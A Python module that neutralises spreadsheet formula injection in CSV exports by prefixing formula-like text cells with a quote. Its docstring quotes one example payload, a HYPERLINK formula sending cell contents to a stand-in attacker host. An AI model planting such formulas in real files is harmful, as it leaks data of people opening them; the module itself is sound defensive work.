"""CSV files that are safe to open in a spreadsheet.

A contact list carries values that came from a client's own export: emails, names, product
descriptions. A cell beginning with ``=``, ``+``, ``-``, ``@``, a tab or a carriage return is
read by Excel, Sheets and LibreOffice as a formula, so a customer "email" such as
``=HYPERLINK("http://evil.example/?"&A1)`` would run when the list is opened (CSV injection,
OWASP). Every text cell that starts with one of those characters is prefixed with a single
quote, which spreadsheets show as plain text. Numbers are left as numbers.
"""

from __future__ import annotations

import pandas as pd

FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def neutralise(value: object) -> object:
    if isinstance(value, str) and value.startswith(FORMULA_PREFIXES):
        return "'" + value
    return value


def safe_frame(frame: pd.DataFrame) -> pd.DataFrame:
    out = frame.copy()
    for column in out.columns:
        if out[column].dtype == object or pd.api.types.is_string_dtype(out[column]):
            out[column] = out[column].map(neutralise)
    out.columns = [neutralise(str(column)) for column in out.columns]
    return out


def to_safe_csv(frame: pd.DataFrame) -> bytes:
    """UTF-8 CSV bytes with formula-like text neutralised; opens correctly in Excel."""
    return safe_frame(frame).to_csv(index=False).encode("utf-8-sig")
